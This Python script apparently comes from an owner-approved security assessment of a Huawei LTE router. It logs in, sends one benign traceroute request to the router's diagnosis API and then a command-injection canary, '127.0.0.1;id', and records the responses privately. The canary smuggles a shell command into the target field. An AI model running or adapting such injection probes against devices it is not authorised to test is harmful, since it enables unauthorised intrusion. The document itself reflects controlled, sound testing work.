#!/usr/bin/env python3
"""Phase 1e owner-approved controlled `api/diagnosis/traceroute` probe.

Uses an authenticated session to send at most:
1. one benign request with target 127.0.0.1 (maxhops=1, timeout=2);
2. only if that request appears accepted, one injection canary request with
   target `127.0.0.1;id`.

Both requests only go to `api/diagnosis/traceroute`; no other state-changing
endpoint is called. Results are read with the read-only
`api/diagnosis/tracerouteresult` endpoint. Raw responses stay under
gitignored recon/private/phase1e/.
"""

from __future__ import annotations

import hashlib
import json
import time
from pathlib import Path
from typing import Any, Callable, Mapping
from urllib.parse import urlparse
from xml.sax.saxutils import escape

import requests
from huawei_lte_api.Connection import Connection

from probe_token_post import error_code, load_env, response_shape

ROOT = Path(__file__).resolve().parents[2]
OUT_DIR = ROOT / "recon" / "private" / "phase1e"
RAW_DIR = OUT_DIR / "raw"

TARGET_ENDPOINT = "api/diagnosis/traceroute"
TARGET_ENDPOINTS = (TARGET_ENDPOINT,)
RESULT_ENDPOINT = "api/diagnosis/tracerouteresult"
BENIGN_TARGET = "127.0.0.1"
CANARY_TARGET = "127.0.0.1;id"
MAXHOPS = 1
TIMEOUT = 2
RESULT_SEARCHING = "2"
RESULT_POLL_SECONDS = 1.0


def build_request_xml(target: str, maxhops: int = MAXHOPS, timeout: int = TIMEOUT) -> bytes:
    return (
        f"<request><target>{escape(str(target))}</target>"
        f"<maxhops>{int(maxhops)}</maxhops>"
        f"<timeout>{int(timeout)}</timeout></request>"
    ).encode("ascii")


def extract_next_tokens(headers: Mapping[str, str]) -> list[str]:
    tokens: list[str] = []
    if "__RequestVerificationTokenone" in headers:
        tokens.append(headers["__RequestVerificationTokenone"])
        if "__RequestVerificationTokentwo" in headers:
            tokens.append(headers["__RequestVerificationTokentwo"])
    elif "__RequestVerificationToken" in headers:
        tokens.append(headers["__RequestVerificationToken"])
    return tokens


def response_accepted(result: dict[str, Any]) -> bool:
    return (
        result.get("status") == 200
        and not result.get("api_error")
        and not result.get("error")
        and result.get("response_shape") in ("xml", "json", "empty")
    )


def post_raw(
    session: requests.Session,
    base: str,
    path: str,
    body: bytes,
    token: str,
    label: str,
    raw_dir: Path,
    token_sink: list[str] | None = None,
) -> dict[str, Any]:
    if path not in TARGET_ENDPOINTS:
        raise ValueError(f"endpoint not allowlisted: {path}")
    if not token:
        raise ValueError("authenticated session missing CSRF token")

    url = f"{base}/{path}"
    try:
        resp = session.post(
            url,
            data=body,
            headers={
                "Content-Type": "application/xml",
                "__RequestVerificationToken": token,
            },
            timeout=30,
            allow_redirects=False,
        )
        content = resp.content
        status = resp.status_code
        content_type = resp.headers.get("Content-Type", "")
        location = resp.headers.get("Location", "")
        next_tokens = extract_next_tokens(resp.headers)
        error = ""
    except requests.RequestException as exc:
        content = b""
        status = 0
        content_type = ""
        location = ""
        next_tokens = []
        error = type(exc).__name__

    if token_sink is not None:
        token_sink.extend(next_tokens)
    shape = response_shape(content, content_type)
    api_error = error_code(content, shape)
    raw_dir.mkdir(parents=True, exist_ok=True)
    raw_path = raw_dir / f"{label}.bin"
    raw_path.write_bytes(content)
    try:
        raw_rel = str(raw_path.relative_to(ROOT))
    except ValueError:
        raw_rel = str(raw_path)
    return {
        "endpoint": path,
        "method": "POST",
        "label": label,
        "status": status,
        "content_type": content_type,
        "length": len(content),
        "response_shape": shape,
        "api_error": api_error,
        "body_sha256": hashlib.sha256(content).hexdigest(),
        "raw_file": raw_rel,
        "redirect_location": location if 300 <= status < 400 else "",
        "error": error,
    }


def read_result(conn: Connection) -> dict[str, Any]:
    try:
        data = conn.get("diagnosis/tracerouteresult")
    except Exception as exc:  # noqa: BLE001 - record per-poll failure only
        return {"ok": False, "error": type(exc).__name__}
    if not isinstance(data, dict):
        return {"ok": True, "result": "", "resultdetail": ""}
    return {
        "ok": True,
        "result": str(data.get("result", "")),
        "resultdetail": str(data.get("resultdetail", "")),
    }


def wait_for_result(
    conn: Connection,
    max_checks: int = 15,
    sleep: Callable[[float], None] = time.sleep,
) -> dict[str, Any]:
    last: dict[str, Any] = {}
    for attempt in range(1, max_checks + 1):
        last = read_result(conn)
        if last.get("ok") and last.get("result") != RESULT_SEARCHING:
            return {"attempts": attempt, "final": last, "finished": True}
        if attempt < max_checks:
            sleep(RESULT_POLL_SECONDS)
    return {"attempts": max_checks, "final": last, "finished": False}


def http_reachable(session: requests.Session, base: str, timeout: float = 3.0) -> bool:
    try:
        resp = session.get(
            f"{base}/api/webserver/SesTokInfo",
            timeout=timeout,
            allow_redirects=False,
        )
        return resp.status_code == 200
    except requests.RequestException:
        return False


def main() -> int:
    env = load_env()
    base = env["ROUTER_URL"].rstrip("/")
    host = urlparse(base).hostname or ""
    if not host:
        raise SystemExit("ROUTER_URL has no hostname")
    OUT_DIR.mkdir(parents=True, exist_ok=True)
    RAW_DIR.mkdir(parents=True, exist_ok=True)

    http = requests.Session()
    if not http_reachable(http, base):
        raise SystemExit("device not reachable before probe")

    pre_result: dict[str, Any] = {}
    post_result: dict[str, Any] = {}
    benign_result_poll: dict[str, Any] | None = None
    canary_result_poll: dict[str, Any] | None = None
    canary: dict[str, Any] | None = None
    canary_sent = False
    benign_accepted = False

    with Connection(
        base,
        username=env["ROUTER_USER"],
        password=env["ROUTER_PASSWORD"],
        requests_session=http,
        timeout=30,
    ) as conn:
        token = conn.request_verification_tokens[0] if conn.request_verification_tokens else ""
        pre_result = read_result(conn)
        token_sink: list[str] = []
        benign = post_raw(
            http,
            base,
            TARGET_ENDPOINT,
            build_request_xml(BENIGN_TARGET),
            token,
            "benign-127.0.0.1",
            RAW_DIR,
            token_sink=token_sink,
        )
        if token_sink:
            token = token_sink.pop(0)
        benign_accepted = response_accepted(benign)
        if benign_accepted:
            benign_result_poll = wait_for_result(conn)
            canary = post_raw(
                http,
                base,
                TARGET_ENDPOINT,
                build_request_xml(CANARY_TARGET),
                token,
                "canary-injection",
                RAW_DIR,
            )
            canary_sent = True
            canary_result_poll = wait_for_result(conn, max_checks=10)
        post_result = read_result(conn)

    post_reachable = http_reachable(http, base)
    result: dict[str, Any] = {
        "date": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "endpoint": TARGET_ENDPOINT,
        "benign_target": BENIGN_TARGET,
        "canary_target": CANARY_TARGET,
        "maxhops": MAXHOPS,
        "timeout": TIMEOUT,
        "pre_result": pre_result,
        "benign_response": benign,
        "benign_accepted": benign_accepted,
        "benign_result_poll": benign_result_poll,
        "canary_sent": canary_sent,
        "canary_response": canary,
        "canary_result_poll": canary_result_poll,
        "post_result": post_result,
        "http_reachable_after": post_reachable,
    }
    out_file = OUT_DIR / "traceroute.json"
    out_file.write_text(json.dumps(result, indent=2, ensure_ascii=False) + "\n")
    out_file.chmod(0o600)

    print(
        "benign status=%s shape=%s api_error=%s length=%s accepted=%s"
        % (
            benign.get("status"),
            benign.get("response_shape"),
            benign.get("api_error") or "-",
            benign.get("length"),
            benign_accepted,
        )
    )
    if benign_result_poll is not None:
        final = benign_result_poll.get("final", {})
        print(
            "benign_result finished=%s attempts=%s result=%s"
            % (
                benign_result_poll.get("finished"),
                benign_result_poll.get("attempts"),
                final.get("result", "-") if isinstance(final, dict) else "-",
            )
        )
    print(f"canary_sent={canary_sent}")
    if canary is not None:
        print(
            "canary status=%s shape=%s api_error=%s length=%s"
            % (
                canary.get("status"),
                canary.get("response_shape"),
                canary.get("api_error") or "-",
                canary.get("length"),
            )
        )
    print(f"http_reachable_after={post_reachable}")
    print(f"written: {out_file}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
